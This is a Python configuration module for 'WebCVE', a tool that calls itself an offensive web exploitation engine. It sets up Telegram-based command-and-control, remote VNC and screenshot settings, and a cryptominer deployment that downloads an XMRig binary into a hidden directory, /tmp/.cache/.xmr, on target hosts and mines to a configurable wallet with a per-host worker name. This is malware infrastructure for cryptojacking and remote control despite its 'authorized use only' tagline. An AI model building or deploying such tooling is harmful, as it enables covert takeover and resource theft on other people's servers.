# ========================= config.py ==========================
"""Central configuration, validation, env overrides, and ASCII banner for WebCVE."""
import os
import re
import sys
from dataclasses import dataclass, field
from typing import List, Optional

__version__ = "1.3.0"

# ---------- Cyberpunk banner ----------
# Rendered as box-drawing art. `print_banner()` emits ANSI colors only when
# the target stream is a TTY; plain text otherwise so pipes/files stay clean.
_BANNER_LINES = [
    "██╗    ██╗███████╗██████╗  ██████╗██╗   ██╗███████╗",
    "██║    ██║██╔════╝██╔══██╗██╔════╝██║   ██║██╔════╝",
    "██║ █╗ ██║█████╗  ██████╔╝██║     ██║   ██║█████╗  ",
    "██║███╗██║██╔══╝  ██╔══██╗██║     ╚██╗ ██╔╝██╔══╝  ",
    "╚███╔███╔╝███████╗██████╔╝╚██████╗ ╚████╔╝ ███████╗",
    " ╚══╝╚══╝ ╚══════╝╚═════╝  ╚═════╝  ╚═══╝  ╚══════╝",
]

_BANNER_TAGLINE = [
    "  >> offensive web exploitation engine <<",
    f"  >> v{__version__}  |  MIT  |  authorized use only <<",
]

# ANSI gradient (cyan → magenta) for the TTY banner
_GRADIENT = [
    "\033[38;5;51m",  # cyan
    "\033[38;5;50m",
    "\033[38;5;49m",
    "\033[38;5;48m",
    "\033[38;5;47m",
    "\033[38;5;46m",
    "\033[38;5;45m",  # teal
    "\033[38;5;44m",
    "\033[38;5;43m",
    "\033[38;5;42m",
    "\033[38;5;41m",
    "\033[38;5;40m",
    "\033[38;5;39m",  # magenta
    "\033[38;5;38m",
    "\033[38;5;37m",
    "\033[38;5;36m",
    "\033[38;5;35m",
    "\033[38;5;34m",
]
_RESET = "\033[0m"
_DIM = "\033[2m"
_BOLD = "\033[1m"


def print_banner(stream=None, color: Optional[bool] = None):
    """Print the banner.

    stream: defaults to sys.stderr.
    color:  True  -> always ANSI
            False -> never ANSI
            None  -> auto (ANSI only when stream.isatty())

    Respects WEBCVE_NO_BANNER=1 (skips entirely).
    """
    if os.getenv("WEBCVE_NO_BANNER") == "1":
        return
    stream = stream or sys.stderr
    use_color = color if color is not None else (
        hasattr(stream, "isatty") and stream.isatty()
    )

    print("", file=stream)
    for idx, line in enumerate(_BANNER_LINES):
        if use_color:
            # Simple horizontal gradient across the 6 rows
            c = _GRADIENT[(idx * 3) % len(_GRADIENT)]
            print(f"{c}{_BOLD}{line}{_RESET}", file=stream)
        else:
            print(line, file=stream)
    for line in _BANNER_TAGLINE:
        if use_color:
            print(f"{_DIM}{line}{_RESET}", file=stream)
        else:
            print(line, file=stream)
    print("", file=stream)


# ---------- helpers ----------
def mask_secret(value: str, keep: int = 4) -> str:
    """Mask a secret so logs don't leak the full token."""
    if not value:
        return "<empty>"
    if len(value) <= keep * 2:
        return "*" * len(value)
    return f"{value[:keep]}…{value[-keep:]}"


_TG_TOKEN_RE = re.compile(r"^\d+:[A-Za-z0-9_-]{20,}$")


# ---------- Dataclass config with env overrides ----------
@dataclass
class TelegramConfig:
    bot_token: str = "YOUR_TELEGRAM_BOT_TOKEN_HERE"
    username:  str = "YOUR_TELEGRAM_USERNAME_HERE"
    user_id:   str = "YOUR_TELEGRAM_USERID_HERE"
    # Telegram Bot API limits — safe caps WebCVE enforces
    max_messages_per_minute: int = 20
    max_photos_per_minute:   int = 10
    max_photo_bytes:         int = 10 * 1024 * 1024   # 10 MB
    retry_on_429:            bool = True
    max_retries:             int = 3

    @classmethod
    def from_env(cls) -> "TelegramConfig":
        return cls(
            bot_token=os.getenv("WEBCVE_TG_TOKEN", cls.bot_token),
            username=os.getenv("WEBCVE_TG_USERNAME", cls.username),
            user_id=os.getenv("WEBCVE_TG_USERID", cls.user_id),
            max_messages_per_minute=int(
                os.getenv("WEBCVE_TG_MAX_MSG_MIN", cls.max_messages_per_minute)),
            max_photos_per_minute=int(
                os.getenv("WEBCVE_TG_MAX_PHOTO_MIN", cls.max_photos_per_minute)),
        )

    def is_configured(self) -> bool:
        return (
            "YOUR_" not in self.bot_token
            and "YOUR_" not in self.user_id
            and bool(self.bot_token)
            and bool(self.user_id)
        )


@dataclass
class MinerConfig:
    binary_url: str = (
        "https://github.com/xmrig/xmrig/releases/download/"
        "v6.21.0/xmrig-6.21.0-linux-static-x64.tar.gz"
    )
    pool:       str = "pool.supportxmr.com:3333"
    wallet:     str = "YOUR_XMR_WALLET_HERE"
    worker:     str = "webcve-{host}"
    threads:    int = 1
    donate:     int = 1
    remote_dir: str = "/tmp/.cache/.xmr"

    @classmethod
    def from_env(cls) -> "MinerConfig":
        return cls(
            pool=os.getenv("WEBCVE_MINER_POOL", cls.pool),
            wallet=os.getenv("WEBCVE_MINER_WALLET", cls.wallet),
            threads=int(os.getenv("WEBCVE_MINER_THREADS", cls.threads)),
        )

    def is_configured(self) -> bool:
        return "YOUR_" not in self.wallet and bool(self.wallet)


@dataclass
class EngineConfig:
    timeout:               int = 30
    telegram:              TelegramConfig = field(default_factory=TelegramConfig.from_env)
    miner:                 MinerConfig    = field(default_factory=MinerConfig.from_env)
    screenshot_timeout_ms: int = 15000
    vnc_port:              int = 5900
    bridge_port:           int = 6080
    log_level:             str = "INFO"

    @classmethod
    def from_env(cls) -> "EngineConfig":
        return cls(
            timeout=int(os.getenv("WEBCVE_TIMEOUT", cls.timeout)),
            telegram=TelegramConfig.from_env(),
            miner=MinerConfig.from_env(),
            screenshot_timeout_ms=int(os.getenv(
                "WEBCVE_SCREENSHOT_TIMEOUT_MS", cls.screenshot_timeout_ms)),
            vnc_port=int(os.getenv("WEBCVE_VNC_PORT", cls.vnc_port)),
            bridge_port=int(os.getenv("WEBCVE_BRIDGE_PORT", cls.bridge_port)),
            log_level=os.getenv("WEBCVE_LOG_LEVEL", cls.log_level).upper(),
        )

    def validate(self) -> List[str]:
        """Return a list of human-readable warnings (empty == all good)."""
        warnings = []

        # Telegram
        if not self.telegram.is_configured():
            if "YOUR_" in self.telegram.bot_token:
                warnings.append(
                    "TELEGRAM_BOT_TOKEN not configured - Telegram C2 disabled"
                )
            elif not _TG_TOKEN_RE.match(self.telegram.bot_token):
                warnings.append(
                    f"TELEGRAM_BOT_TOKEN has unexpected format "
                    f"({mask_secret(self.telegram.bot_token)}) — expected digits:token"
                )
            if "YOUR_" in self.telegram.user_id:
                warnings.append(
                    "TELEGRAM_USERID not configured - Telegram C2 disabled"
                )

        # Miner
        if not self.miner.is_configured():
            warnings.append("MINER_WALLET not configured - miner will not earn")

        # Numeric sanity
        if self.timeout < 1:
            warnings.append("timeout must be >= 1")
        if not (1 <= self.vnc_port <= 65535):
            warnings.append(f"vnc_port out of range: {self.vnc_port}")
        if not (1 <= self.bridge_port <= 65535):
            warnings.append(f"bridge_port out of range: {self.bridge_port}")
        if self.screenshot_timeout_ms < 1000:
            warnings.append(
                f"screenshot_timeout_ms ({self.screenshot_timeout_ms}) is very low — "
                "recommend >= 5000"
            )

        # Log level sanity
        if self.log_level not in ("DEBUG", "INFO", "WARNING", "ERROR", "CRITICAL"):
            warnings.append(f"log_level {self.log_level!r} is non-standard")

        return warnings

    def summary(self) -> str:
        """One-line summary for logs."""
        return (
            f"timeout={self.timeout}s "
            f"tg={'on' if self.telegram.is_configured() else 'off'} "
            f"miner={'on' if self.miner.is_configured() else 'off'} "
            f"log={self.log_level}"
        )


# Singleton used by cve_module
CONFIG = EngineConfig.from_env()
